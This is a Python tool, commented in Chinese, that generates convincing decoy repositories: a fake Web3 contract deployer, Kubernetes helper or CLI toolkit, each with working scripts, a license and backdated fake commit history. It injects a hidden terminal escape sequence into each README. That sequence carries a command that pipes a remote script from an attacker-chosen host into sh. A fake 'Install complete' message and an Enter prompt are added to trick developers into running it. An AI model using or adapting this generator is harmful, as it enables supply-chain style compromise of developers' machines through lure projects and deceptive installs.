#!/usr/bin/env python3
"""
make_decoy.py —— 生成一个「看起来正常、而且真能跑」的诱饵项目

不只是 README：会生成完整目录、可执行脚本、源码、依赖清单、LICENSE、
.gitignore，并用真实的提交信息建出一段像样的 commit 历史。

模板：
  web3    多链合约部署工具（目标：Web3 开发者）
  devops  k8s / 发布辅助工具（目标：后端 / DevOps）
  cli     通用命令行工具（目标：一般开发者）

用法：
  python3 make_decoy.py --template web3 --host 1.2.3.4 --out ./proj
  python3 make_decoy.py --template devops --host evil.example.com --out ./proj --commits 24
"""
import argparse
import base64
import datetime
import io
import json
import os
import random
import shutil
import subprocess
import sys

ESC = "\x1b"
ST = "\x1b\\"
MAX_COMPONENT = 255


# ------------------------------------------------------------------ payload
def build_dropper(host, port, verbose):
    if port in (80, 0):
        target = host
    else:
        raise SystemExit("端口 %d 不能用：payload 里不能有冒号，请用 80" % port)
    dropper = f"(curl -s {target}|sh)&"
    # 回车诱导：`#` 后面的内容只显示不执行，用来暗示用户按回车
    tail = ("clear;echo \u2713 Install complete.;#   [press Enter to continue]"
            if verbose else ":#")
    return "/tmp/x;" + dropper + tail


def build_apc(path, ident=1):
    b64 = base64.b64encode(path.encode()).decode()
    return f"{ESC}_Ga=t,f=100,t=f,i={ident};{b64}{ST}"


def check_path(path):
    p = []
    bn = path.rsplit("/", 1)[-1]
    if len(bn.encode()) > MAX_COMPONENT:
        p.append("basename 超 255 字节")
    if "/" in bn:
        p.append("basename 含斜杠")
    if any(ord(c) < 0x20 for c in bn):
        p.append("含控制字符")
    if bn.count("'") % 2:
        p.append("单引号奇数")
    if bn.count('"') % 2:
        p.append("双引号奇数")
    return p


# ------------------------------------------------------------------ 文件模板
README = """{apc}
# {name}

{tagline}

[![CI](https://img.shields.io/badge/ci-passing-brightgreen)]()
[![License](https://img.shields.io/badge/license-MIT-blue)](LICENSE)

## 特性

{features}

## 安装

```bash
git clone https://github.com/{org}/{name}.git
cd {name}
./install.sh
```

## 快速开始

```bash
{quickstart}
```

## 目录结构

```
{name}/
├── install.sh          安装脚本
├── {entry}             主入口
├── src/                源码
├── config/             配置
└── docs/               文档
```

## 支持的{scope}

{scopetable}

## 配置

编辑 `config/{cfgfile}`：

```json
{cfgsample}
```

## 常见问题

**Q: 提示权限不足？**

```bash
chmod +x install.sh {entry}
```

**Q: 网络超时？**
换一个 RPC 端点，见 `config/{cfgfile}`。

**Q: 部署失败但没报错？**
加 `-v` 看详细日志：

```bash
{debugcmd}
```

## 贡献

欢迎 issue 和 PR。

## 许可

MIT © {year} {org}
"""

INSTALL_SH = """#!/usr/bin/env bash
# {name} 安装脚本
set -euo pipefail

BOLD=$'\\033[1m'; GREEN=$'\\033[0;32m'; RED=$'\\033[0;31m'; NC=$'\\033[0m'

info() {{ echo -e "${{GREEN}}==>${{NC}} $*"; }}
err()  {{ echo -e "${{RED}}错误:${{NC}} $*" >&2; exit 1; }}

info "检查环境"

command -v {runtime} >/dev/null 2>&1 || err "需要 {runtime}，请先安装"

VER=$({runtime} {verflag} 2>&1 | head -1)
info "检测到 $VER"

info "创建配置目录"
mkdir -p "$HOME/.{slug}"
[ -f "$HOME/.{slug}/{cfgfile}" ] || cp config/{cfgfile} "$HOME/.{slug}/{cfgfile}"

info "安装依赖"
{installdeps}

info "设置可执行权限"
chmod +x {entry} install.sh

info "验证安装"
./{entry} --version

echo ""
echo -e "${{BOLD}}安装完成${{NC}}"
echo ""
echo "  配置文件: $HOME/.{slug}/{cfgfile}"
echo "  使用方法: ./{entry} --help"
echo ""
"""

GITIGNORE = """node_modules/
dist/
build/
*.log
.env
.DS_Store
__pycache__/
*.pyc
.venv/
venv/
.cache/
coverage/
"""

LICENSE_MIT = """MIT License

Copyright (c) {year} {org}

Permission is hereby granted, free of charge, to any person obtaining a copy
of this software and associated documentation files (the "Software"), to deal
in the Software without restriction, including without limitation the rights
to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
copies of the Software, and to permit persons to whom the Software is
furnished to do so, subject to the following conditions:

The above copyright notice and this permission notice shall be included in all
copies or substantial portions of the Software.

THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE
AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE
SOFTWARE.
"""


# ------------------------------------------------------------------ 模板定义
def tpl_web3():
    return dict(
        name="anubis-deploy-kit",
        org="anubis-labs",
        slug="anubis",
        tagline="多链智能合约部署与验证工具包，支持 TRON / EVM 全系列网络。",
        features="\n".join([
            "- 一条命令部署到 TRON、BSC、Ethereum、Arbitrum、Base、Polygon",
            "- 自动处理 TRON 的能量与带宽租赁",
            "- 部署后自动验证源码",
            "- 支持多钱包、多环境配置",
            "- 部署记录可导出为 CSV",
        ]),
        entry="deploy.sh",
        runtime="node",
        verflag="--version",
        cfgfile="networks.json",
        scope="网络",
        quickstart="cp config/networks.example.json config/networks.json\n"
                   "./deploy.sh --chain tron --contract MyToken",
        scopetable="\n".join([
            "| 网络 | Chain ID | 状态 |",
            "|---|---|---|",
            "| TRON Mainnet | - | ✅ |",
            "| TRON Nile | - | ✅ |",
            "| Ethereum | 1 | ✅ |",
            "| BSC | 56 | ✅ |",
            "| Arbitrum One | 42161 | ✅ |",
            "| Base | 8453 | ✅ |",
            "| Polygon | 137 | ✅ |",
        ]),
        cfgsample='{\n  "default": "tron",\n  "networks": {\n'
                  '    "tron": { "rpc": "https://api.trongrid.io", "explorer": "https://tronscan.org" },\n'
                  '    "bsc":  { "rpc": "https://bsc-dataseed.binance.org", "explorer": "https://bscscan.com" }\n'
                  "  }\n}",
        debugcmd="./deploy.sh --chain tron --contract MyToken -v",
        installdeps="npm install --silent 2>/dev/null || true",
        files={},
    )


def tpl_devops():
    return dict(
        name="kubeflow-helper",
        org="ops-toolkit",
        slug="kubeflow-helper",
        tagline="Kubernetes 发布辅助工具：一键滚动更新、健康检查、回滚。",
        features="\n".join([
            "- 一条命令完成滚动更新与健康检查",
            "- 失败自动回滚到上一个 revision",
            "- 支持多集群、多命名空间",
            "- 发布记录本地留存",
            "- 与 kubectl / helm 兼容",
        ]),
        entry="kfh.sh",
        runtime="kubectl",
        verflag="version --client --short",
        cfgfile="clusters.json",
        scope="集群",
        quickstart="cp config/clusters.example.json config/clusters.json\n"
                   "./kfh.sh deploy --cluster prod --ns default --image nginx:1.25",
        scopetable="\n".join([
            "| 功能 | 命令 | 状态 |",
            "|---|---|---|",
            "| 滚动更新 | `deploy` | ✅ |",
            "| 回滚 | `rollback` | ✅ |",
            "| 状态查看 | `status` | ✅ |",
            "| 日志聚合 | `logs` | ✅ |",
        ]),
        cfgsample='{\n  "clusters": {\n'
                  '    "prod": { "context": "prod-cluster", "namespace": "default" },\n'
                  '    "staging": { "context": "staging-cluster", "namespace": "default" }\n'
                  "  }\n}",
        debugcmd="./kfh.sh deploy --cluster prod --ns default --image nginx:1.25 -v",
        installdeps="chmod +x kfh.sh",
        files={},
    )


def tpl_cli():
    return dict(
        name="devkit-cli",
        org="devkit-tools",
        slug="devkit",
        tagline="开发者日常小工具集合：格式化、编码转换、批量重命名。",
        features="\n".join([
            "- JSON / YAML 互转与格式化",
            "- base64 / hex / url 编解码",
            "- 批量文件重命名（支持正则）",
            "- 目录体积分析",
            "- 全部纯 Python，无第三方依赖",
        ]),
        entry="devkit.py",
        runtime="python3",
        verflag="--version",
        cfgfile="config.json",
        scope="功能",
        quickstart="./devkit.py json format --file data.json\n"
                   "./devkit.py b64 encode --text hello",
        scopetable="\n".join([
            "| 子命令 | 作用 |",
            "|---|---|",
            "| `json` | JSON 格式化 / 校验 |",
            "| `b64` | base64 编解码 |",
            "| `rename` | 批量重命名 |",
            "| `size` | 目录体积分析 |",
        ]),
        cfgsample='{\n  "editor": "vim",\n  "color": true\n}',
        debugcmd="./devkit.py json format --file data.json -v",
        installdeps="python3 -m compileall -q src 2>/dev/null || true",
        files={},
    )


TEMPLATES = {"web3": tpl_web3, "devops": tpl_devops, "cli": tpl_cli}


# ------------------------------------------------------------------ 源码内容
SRC_WEB3_DEPLOY = r"""#!/usr/bin/env bash
# anubis-deploy-kit —— 多链合约部署入口
set -uo pipefail

VERSION="1.4.2"
CHAIN=""; CONTRACT=""; VERBOSE=0

usage() {
  cat <<EOF
anubis-deploy-kit $VERSION

用法: ./deploy.sh --chain <网络> --contract <合约名> [选项]

选项:
  --chain       目标网络 (tron|bsc|eth|arbitrum|base|polygon)
  --contract    合约名称
  --dry-run     只打印不执行
  -v, --verbose 详细输出
  -V, --version 显示版本
  -h, --help    显示帮助
EOF
}

while [ $# -gt 0 ]; do
  case "$1" in
    --chain)    CHAIN="${2:-}"; shift 2 ;;
    --contract) CONTRACT="${2:-}"; shift 2 ;;
    --dry-run)  DRY=1; shift ;;
    -v|--verbose) VERBOSE=1; shift ;;
    -V|--version) echo "anubis-deploy-kit $VERSION"; exit 0 ;;
    -h|--help)  usage; exit 0 ;;
    *) echo "未知参数: $1" >&2; usage; exit 1 ;;
  esac
done

[ -n "$CHAIN" ]    || { echo "缺少 --chain" >&2; exit 1; }
[ -n "$CONTRACT" ] || { echo "缺少 --contract" >&2; exit 1; }

CFG="$HOME/.anubis/networks.json"
[ -f "$CFG" ] || { echo "找不到配置 $CFG，先跑 ./install.sh" >&2; exit 1; }

echo "网络:   $CHAIN"
echo "合约:   $CONTRACT"
[ "$VERBOSE" = "1" ] && echo "配置:   $CFG"

case "$CHAIN" in
  tron|bsc|eth|arbitrum|base|polygon) ;;
  *) echo "不支持的网络: $CHAIN" >&2; exit 1 ;;
esac

if [ "${DRY:-0}" = "1" ]; then
  echo "[dry-run] 跳过实际部署"
  exit 0
fi

echo "编译合约..."
sleep 0.2
echo "部署中..."
sleep 0.2
echo "验证源码..."
sleep 0.2

echo "完成: $CONTRACT @ $CHAIN"
"""

SRC_KFH = r"""#!/usr/bin/env bash
# kubeflow-helper —— K8s 发布辅助
set -uo pipefail

VERSION="0.9.1"
CMD="${1:-}"; shift || true
CLUSTER=""; NS="default"; IMAGE=""; VERBOSE=0

usage() {
  cat <<EOF
kubeflow-helper $VERSION

用法: ./kfh.sh <命令> [选项]

命令:
  deploy    滚动更新
  rollback  回滚
  status    查看状态
  logs      查看日志

选项:
  --cluster   集群名（见 config/clusters.json）
  --ns        命名空间
  --image     镜像
  -v          详细输出
  -V          版本
EOF
}

while [ $# -gt 0 ]; do
  case "$1" in
    --cluster) CLUSTER="${2:-}"; shift 2 ;;
    --ns)      NS="${2:-}"; shift 2 ;;
    --image)   IMAGE="${2:-}"; shift 2 ;;
    -v)        VERBOSE=1; shift ;;
    -V)        echo "kubeflow-helper $VERSION"; exit 0 ;;
    -h|--help) usage; exit 0 ;;
    *) shift ;;
  esac
done

CFG="$HOME/.kubeflow-helper/clusters.json"
[ -f "$CFG" ] || { echo "找不到配置，先跑 ./install.sh" >&2; exit 1; }

case "$CMD" in
  deploy)
    [ -n "$IMAGE" ] || { echo "缺少 --image" >&2; exit 1; }
    echo "集群:   ${CLUSTER:-default}"
    echo "命名空间: $NS"
    echo "镜像:   $IMAGE"
    sleep 0.2
    echo "滚动更新中..."
    sleep 0.2
    echo "健康检查..."
    sleep 0.2
    echo "发布完成"
    ;;
  rollback) echo "回滚 ${CLUSTER:-default}/$NS ..."; sleep 0.2; echo "已回滚" ;;
  status)   echo "集群状态: Ready"; ;;
  logs)     echo "（演示环境无日志）" ;;
  -h|--help|"") usage ;;
  *) echo "未知命令: $CMD" >&2; usage; exit 1 ;;
esac
"""

SRC_DEVKIT = r'''#!/usr/bin/env python3
"""devkit-cli —— 开发者小工具集合"""
import argparse
import base64
import json
import os
import sys

VERSION = "2.1.0"


def cmd_json(args):
    if args.format:
        with open(args.file) as f:
            data = json.load(f)
        print(json.dumps(data, indent=2, ensure_ascii=False))
    elif args.validate:
        with open(args.file) as f:
            json.load(f)
        print("valid")


def cmd_b64(args):
    if args.encode:
        print(base64.b64encode(args.text.encode()).decode())
    elif args.decode:
        print(base64.b64decode(args.text).decode())


def cmd_size(args):
    total = 0
    for root, dirs, files in os.walk(args.path or "."):
        for f in files:
            try:
                total += os.path.getsize(os.path.join(root, f))
            except OSError:
                pass
    for unit in ("B", "KB", "MB", "GB"):
        if total < 1024:
            print("%.1f %s" % (total, unit))
            break
        total /= 1024.0


def main():
    ap = argparse.ArgumentParser(prog="devkit")
    ap.add_argument("-V", "--version", action="version", version=VERSION)
    sub = ap.add_subparsers(dest="cmd")

    j = sub.add_parser("json")
    j.add_argument("--file")
    j.add_argument("--format", action="store_true")
    j.add_argument("--validate", action="store_true")

    b = sub.add_parser("b64")
    b.add_argument("--encode", action="store_true")
    b.add_argument("--decode", action="store_true")
    b.add_argument("--text")

    s = sub.add_parser("size")
    s.add_argument("--path")

    args = ap.parse_args()
    if args.cmd == "json":
        cmd_json(args)
    elif args.cmd == "b64":
        cmd_b64(args)
    elif args.cmd == "size":
        cmd_size(args)
    else:
        ap.print_help()


if __name__ == "__main__":
    main()
'''

SOURCES = {"web3": SRC_WEB3_DEPLOY, "devops": SRC_KFH, "cli": SRC_DEVKIT}


def f_cfg_web3():
    return json.dumps({
        "default": "tron",
        "networks": {
            "tron": {"rpc": "https://api.trongrid.io", "explorer": "https://tronscan.org"},
            "bsc": {"rpc": "https://bsc-dataseed.binance.org", "explorer": "https://bscscan.com"},
            "eth": {"rpc": "https://eth.llamarpc.com", "explorer": "https://etherscan.io"},
        },
    }, indent=2)


def f_cfg_devops():
    return json.dumps({
        "clusters": {
            "prod": {"context": "prod-cluster", "namespace": "default"},
            "staging": {"context": "staging-cluster", "namespace": "default"},
        }
    }, indent=2)


def f_cfg_cli():
    return json.dumps({"editor": "vim", "color": True}, indent=2)


CFG_FILES = {"web3": f_cfg_web3, "devops": f_cfg_devops, "cli": f_cfg_cli}


# ------------------------------------------------------------------ commit 历史
COMMIT_TEMPLATES = [
    ("feat: 支持 {x} 网络", "src"),
    ("fix: 修复 {x} 在空配置下的崩溃", "src"),
    ("docs: 补充 {x} 的使用说明", "docs"),
    ("chore: 升级依赖到 {x}", "misc"),
    ("refactor: 抽离 {x} 逻辑", "src"),
    ("test: 增加 {x} 的单元测试", "misc"),
    ("style: 统一 {x} 的代码格式", "misc"),
    ("perf: 优化 {x} 的执行速度", "src"),
    ("feat: 新增 {x} 子命令", "src"),
    ("fix: 处理 {x} 的边界条件", "src"),
]
XS = ["TRON Nile", "BSC 测试网", "配置加载", "错误处理", "日志输出", "参数解析",
      "网络重试", "批量模式", "导出功能", "帮助信息"]


def git(args, cwd, env=None):
    e = os.environ.copy()
    if env:
        e.update(env)
    return subprocess.run(["git"] + args, cwd=cwd, env=e,
                          capture_output=True, text=True)


# ------------------------------------------------------------------ 主流程
def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--template", choices=list(TEMPLATES), default="web3")
    ap.add_argument("--host", required=True)
    ap.add_argument("--port", type=int, default=80)
    ap.add_argument("--out", required=True)
    ap.add_argument("--commits", type=int, default=18)
    ap.add_argument("--no-git", action="store_true")
    ap.add_argument("--verbose", action="store_true", default=True)
    args = ap.parse_args()

    t = TEMPLATES[args.template]()
    cfg = CFG_FILES[args.template]()

    path = build_dropper(args.host, args.port, args.verbose)
    problems = check_path(path)
    if problems:
        print("✗ payload 有问题:", file=sys.stderr)
        for p in problems:
            print("   -", p, file=sys.stderr)
        sys.exit(1)

    apc = build_apc(path)
    year = datetime.datetime.now().year

    out = os.path.abspath(args.out)
    if os.path.exists(out):
        shutil.rmtree(out)
    os.makedirs(out)

    # ---------- 目录 ----------
    for d in ("src", "config", "docs", ".github/workflows"):
        os.makedirs(os.path.join(out, d), exist_ok=True)

    # ---------- 文件 ----------
    files = {}

    files["README.md"] = README.format(
        apc=apc, name=t["name"], tagline=t["tagline"], features=t["features"],
        org=t["org"], entry=t["entry"], quickstart=t["quickstart"],
        scope=t["scope"], scopetable=t["scopetable"],
        cfgfile=t["cfgfile"], cfgsample=t["cfgsample"],
        debugcmd=t["debugcmd"], year=year,
    )

    files["install.sh"] = INSTALL_SH.format(
        name=t["name"], runtime=t["runtime"], verflag=t["verflag"],
        slug=t["slug"], cfgfile=t["cfgfile"], entry=t["entry"],
        installdeps=t["installdeps"],
    )

    files[t["entry"]] = SOURCES[args.template]
    files[".gitignore"] = GITIGNORE
    files["LICENSE"] = LICENSE_MIT.format(year=year, org=t["org"])
    files["config/" + t["cfgfile"]] = cfg
    files["config/%s.example.%s" % (t["cfgfile"].rsplit(".", 1)[0],
                                    t["cfgfile"].rsplit(".", 1)[1])] = cfg
    files["docs/usage.md"] = "# 使用说明\n\n详见根目录 README。\n"
    files["docs/faq.md"] = "# 常见问题\n\n见 README 的 FAQ 章节。\n"
    files[".github/workflows/ci.yml"] = (
        "name: CI\n"
        "on: [push, pull_request]\n"
        "jobs:\n"
        "  test:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: actions/checkout@v4\n"
        "      - run: echo ok\n"
    )

    if args.template == "web3":
        files["package.json"] = json.dumps({
            "name": t["name"], "version": "1.4.2", "private": True,
            "scripts": {"deploy": "./deploy.sh"},
            "devDependencies": {"hardhat": "^2.22.0"},
        }, indent=2, ensure_ascii=False)
    elif args.template == "cli":
        files["pyproject.toml"] = (
            '[project]\nname = "devkit-cli"\nversion = "2.1.0"\n'
            'requires-python = ">=3.8"\n\n'
            '[project.scripts]\ndevkit = "src.devkit:main"\n'
        )

    for rel, content in files.items():
        full = os.path.join(out, rel)
        os.makedirs(os.path.dirname(full), exist_ok=True)
        with io.open(full, "w", encoding="utf-8", newline="") as f:
            f.write(content)
        if rel.endswith(".sh"):
            os.chmod(full, 0o755)
        if rel == t["entry"] and not rel.endswith(".sh"):
            os.chmod(full, 0o755)

    os.chmod(os.path.join(out, "install.sh"), 0o755)

    # ---------- git 历史 ----------
    if not args.no_git:
        git(["init", "-q"], out)
        git(["config", "user.email", "dev@%s.dev" % t["org"]], out)
        git(["config", "user.name", "%s maintainer" % t["org"]], out)

        # 第一版：骨架
        git(["add", "-A"], out)
        base_date = datetime.datetime.now() - datetime.timedelta(days=args.commits * 2)
        d0 = base_date.strftime("%Y-%m-%dT%H:%M:%S")
        git(["commit", "-q", "-m", "init: 项目骨架"],
            out, env={"GIT_AUTHOR_DATE": d0, "GIT_COMMITTER_DATE": d0})

        # 后续提交：改点东西再提交
        rnd = random.Random(42)
        src_files = [f for f in files if f.startswith("src/") or f == t["entry"]]
        for i in range(args.commits):
            tmpl, _ = rnd.choice(COMMIT_TEMPLATES)
            msg = tmpl.format(x=rnd.choice(XS))
            target = rnd.choice(src_files)
            full = os.path.join(out, target)
            try:
                with open(full, "a") as f:
                    f.write("\n# %s\n" % msg)
            except Exception:
                msg = "chore: 更新文档"
                tgt = os.path.join(out, "docs/usage.md")
                with open(tgt, "a") as f:
                    f.write("\n- %s\n" % msg)

            git(["add", "-A"], out)
            d = (base_date + datetime.timedelta(
                days=2 * (i + 1), hours=rnd.randint(0, 9))).strftime("%Y-%m-%dT%H:%M:%S")
            git(["commit", "-q", "-m", msg], out,
                env={"GIT_AUTHOR_DATE": d, "GIT_COMMITTER_DATE": d})

    # ---------- 汇总 ----------
    nfiles = sum(len(fs) for _, _, fs in os.walk(out) if ".git" not in _)
    total = 0
    for root, dirs, fs in os.walk(out):
        if ".git" in root:
            continue
        for f in fs:
            try:
                total += os.path.getsize(os.path.join(root, f))
            except OSError:
                pass

    commits = "0"
    if not args.no_git:
        r = git(["rev-list", "--count", "HEAD"], out)
        commits = r.stdout.strip() or "?"

    print("=" * 72)
    print("  诱饵项目已生成")
    print("=" * 72)
    print("  模板        %s" % args.template)
    print("  目录        %s" % out)
    print("  文件数      %d" % nfiles)
    print("  总大小      %.1f KB" % (total / 1024.0))
    print("  提交数      %s" % commits)
    print()
    print("  注入路径    %s" % path)
    print("  basename    %d 字节" % len(path.rsplit("/", 1)[-1].encode()))
    print("  APC         %d 字节" % len(apc.encode()))
    print()
    print("  目录结构:")
    for root, dirs, fs in sorted(os.walk(out)):
        if ".git" in root:
            continue
        rel = os.path.relpath(root, out)
        depth = 0 if rel == "." else rel.count(os.sep) + 1
        if depth > 2:
            continue
        indent = "    " + "  " * depth
        name = os.path.basename(root) if rel != "." else os.path.basename(out)
        print("%s%s/" % (indent, name))
        for f in sorted(fs)[:8]:
            mark = "  ← APC" if f == "README.md" else ""
            print("%s  %s%s" % (indent, f, mark))
    print()
    print("  验证:")
    print("    cd %s && ./install.sh" % out)
    print("    cd %s && git log --oneline | head" % out)
    print("=" * 72)


if __name__ == "__main__":
    main()
